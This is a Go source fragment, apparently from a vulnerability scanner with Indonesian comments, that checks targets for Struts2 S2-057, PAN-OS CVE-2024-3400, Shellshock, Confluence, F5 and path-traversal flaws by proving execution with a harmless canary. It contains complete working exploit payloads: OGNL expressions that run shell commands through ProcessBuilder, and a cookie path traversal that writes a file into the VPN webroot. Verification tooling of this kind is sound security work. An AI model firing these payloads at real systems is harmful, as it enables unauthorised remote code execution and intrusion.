// mem-bootstrap shell (Apache mod_cgi, Struts2, Drupalgeddon2).
func cveMatchShellshock(body string, _ http.Header, canary string) (string, bool) {
	if cmdEchoReflected(body, canary) || !strings.Contains(body, canary) {
		return "", false
	}
	if !cmdHasIDOutput(body) {
		return "", false
	}
	if line, ok := exploitSigLine(body, "uid=", cvePocPreviewLen); ok {
		return line, true
	}
	return "", false
}

// cveMatchTraversal: bukti baca file — baris passwd root di body.
func cveMatchTraversal(body string, _ http.Header, _ string) (string, bool) {
	if line, ok := exploitSigLine(body, "root:", cvePocPreviewLen); ok {
		return line, true
	}
	return "", false
}

// cveMatchConfluence: output perintah ada di header X-Cmd-Response
// (OGNL menyetel header), memuat canary per-request + signature id.
func cveMatchConfluence(_ string, hdr http.Header, canary string) (string, bool) {
	v := hdr.Get("X-Cmd-Response")
	if v == "" {
		return "", false
	}
	if !strings.Contains(v, canary) || !cmdHasIDOutput(v) {
		return "", false
	}
	if line, ok := exploitSigLine(v, "uid=", cvePocPreviewLen); ok {
		return line, true
	}
	return "", false
}

// cveMatchF5: respons util/bash (CVE-2022-1388) memuat field JSON
// commandResult (hasil eksekusi, BUKAN bagian request) + canary +
// output `id` di dalamnya. Gerbang anti-echo berbasis token tidak dipakai:
// respons sah juga memuat utilCmdArgs (echo argumen perintah); echo polos
// tetap gugur karena request tidak memuat kata "commandResult".
func cveMatchF5(body string, _ http.Header, canary string) (string, bool) {
	i := strings.Index(body, "commandResult")
	if i < 0 {
		return "", false
	}
	rest := body[i:]
	if !strings.Contains(rest, canary) || !cmdHasIDOutput(rest) {
		return "", false
	}
	if line, ok := exploitSigLine(rest, canary, cvePocPreviewLen); ok {
		return line, true
	}
	return "", false
}

// cveS2057Exprs: dua keluarga payload S2-057 TETAP. Keluarga 1
// (allowStaticMethodAccess + ProcessBuilder + IOUtils→OutputStream, ala
// 2.3.x) dan keluarga 2 (DEFAULT_MEMBER_ACCESS + OgnlUtil clear +
// getWriter, ala 2.5.x). Beda versi Struts → TIDAK ekuivalen; flow
// mencoba keduanya berurutan.
//
// Perintah recon `echo <canary> $(id)` (substitusi, TANPA `;`): titik-koma
// di path akan dipotong Tomcat sebagai parameter path sebelum Struts
// melihatnya — PoC publik pun menghindari `;` di namespace.
func cveS2057Exprs(canary string) []string {
	return []string{
		"${(#_memberAccess['allowStaticMethodAccess']=true)." +
			"(#cmd='echo " + canary + " $(id)')." +
			"(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))." +
			"(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'bash','-c',#cmd}))." +
			"(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start())." +
			"(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))." +
			"(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}",
		"${(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)." +
			"(#ct=#request['struts.valueStack'].context)." +
			"(#cr=#ct['com.opensymphony.xwork2.ActionContext.container'])." +
			"(#ou=#cr.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))." +
			"(#ou.getExcludedPackageNames().clear()).(#ou.getExcludedClasses().clear())." +
			"(#ct.setMemberAccess(#dm))." +
			"(#cmd='echo " + canary + " $(id)')." +
			"(#cmds={'bash','-c',#cmd})." +
			"(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start())." +
			"(#w=@org.apache.struts2.ServletActionContext@getResponse().getWriter())." +
			"(#w.println(@org.apache.commons.io.IOUtils@toString(#process.getInputStream()))).(#w.close())}",
	}
}

// cveS2057Escape meng-escape expr untuk dipakai sebagai segmen path:
// semua byte non-unreserved di-escape, KECUALI `/` yang dibiarkan mentah —
// mengikuti PoC publik (argumen shell seperti `/c` dan `/etc/passwd` harus
// sampai apa adanya; %2F ditolak Tomcat secara default).
func cveS2057Escape(expr string) string {
	var b strings.Builder
	b.Grow(len(expr) * 2)
	for i := 0; i < len(expr); i++ {
		ch := expr[i]
		switch {
		case ch >= 'a' && ch <= 'z', ch >= 'A' && ch <= 'Z', ch >= '0' && ch <= '9',
			ch == '-', ch == '_', ch == '.', ch == '~', ch == '/':
			b.WriteByte(ch)
		default:
			fmt.Fprintf(&b, "%%%02X", ch)
		}
	}
	return b.String()
}

// cveS2057Suffixes: action per keluarga (path publik PoC memakai
// /help.action dan /actionChain1.action).
var cveS2057Suffixes = []string{"/help.action", "/actionChain1.action"}

// cveS2057Tokens: fragmen payload mentah untuk gerbang anti-echo flow
// (baseline tidak tersedia di flow — kemunculan apa pun = refleksi).
var cveS2057Tokens = []string{
	"_memberAccess", "allowStaticMethodAccess", "DEFAULT_MEMBER_ACCESS", "ProcessBuilder",
}

// cveFlowS2057: coba kedua keluarga payload S2-057 berurutan untuk satu
// canary; keluarga pertama yang mem-bukti menang. Verifikasi = flow kedua
// dengan canary baru (keluarga yang sama harus mengeksekusi ulang).
func cveFlowS2057(ctx context.Context, c *vulnClient, target, canary string, used *int) (string, bool, error) {
	exprs := cveS2057Exprs(canary)
	for i, expr := range exprs {
		_, hdr, body, err := cveFetch(ctx, c, target, cveReq{
			method: "GET", path: "/" + cveS2057Escape(expr) + cveS2057Suffixes[i],
		}, used)
		if errors.Is(err, errExploitBudget) {
			return "", false, err
		}
		if err != nil {
			continue
		}
		if exploitTokensReflected(body, cveS2057Tokens, "") {
			continue
		}
		if ev, ok := cveMatchShellshock(body, hdr, canary); ok {
			return fmt.Sprintf("keluarga payload %d (%s): %s", i+1, strings.TrimPrefix(cveS2057Suffixes[i], "/"), ev), true, nil
		}
	}
	return "", false, nil
}

// cveFlowPanOS: bukti TULIS-BACA file canary CVE-2024-3400 (tiga langkah):
// GET file (harus 404) → POST hipreport dengan Cookie SESSID traversal
// (menulis file ke webroot) → GET ulang (≠404 = file ada). Hanya langkah
// tulis yang dijalankan; langkah eksekusi penuh via cron bersifat
// out-of-band dan TIDAK dilakukan. Satu file canary bernama acak per
// percobaan; verifikasi = urutan penuh dengan canary kedua.
func cveFlowPanOS(ctx context.Context, c *vulnClient, target, canary string, used *int) (string, bool, error) {
	path := "/global-protect/portal/images/" + canary + ".txt"

	// Langkah 1: file belum ada → 404 (kalau bukan 404, tidak bisa
	// dibedakan dari file yang memang ada → jangan klaim).
	st1, _, _, err := cveFetch(ctx, c, target, cveReq{method: "GET", path: path}, used)
	if errors.Is(err, errExploitBudget) {
		return "", false, err
	}
	if err != nil {
		return "", false, err
	}
	if st1 != http.StatusNotFound {
		return "", false, nil
	}

	// Langkah 2: tulis lewat traversal SESSID (body form TETAP dari PoC
	// publik; isi field tidak dieksekusi — hanya nama file canary yang
	// berarti).
	_, _, body2, err := cveFetch(ctx, c, target, cveReq{
		method: "POST", path: "/ssl-vpn/hipreport.esp",
		header: map[string]string{
			"Content-Type": "application/x-www-form-urlencoded",
			"Cookie":       "SESSID=/../../../var/appweb/sslvpndocs" + path + ";",
		},
		body: "user=global&portal=global&authcookie=e51140e4-4ee3-4ced-9373-96160d68&domain=global&computer=global&client-ip=global&client-ipv6=global&md5-sum=global&gwHipReportCheck=global",
	}, used)
	if errors.Is(err, errExploitBudget) {
		return "", false, err
	}
	if err != nil {
		return "", false, err
	}
	// Anti-echo: respons yang meng-echo path traversal mentah = refleksi
	// (atau halaman debug), bukan bukti tulis.
	if strings.Contains(body2, "../../../") {
		return "", false, nil
	}

	// Langkah 3: file sekarang ada → ≠404 (403/200).
	st3, _, _, err := cveFetch(ctx, c, target, cveReq{method: "GET", path: path}, used)
	if errors.Is(err, errExploitBudget) {
		return "", false, err
	}
	if err != nil {
		return "", false, err
	}
	if st3 == http.StatusNotFound {
		return "", false, nil
	}
	return fmt.Sprintf("file canary %s.txt: 404 → ditulis via SESSION traversal → HTTP %d (file ada)", canary, st3), true, nil
}
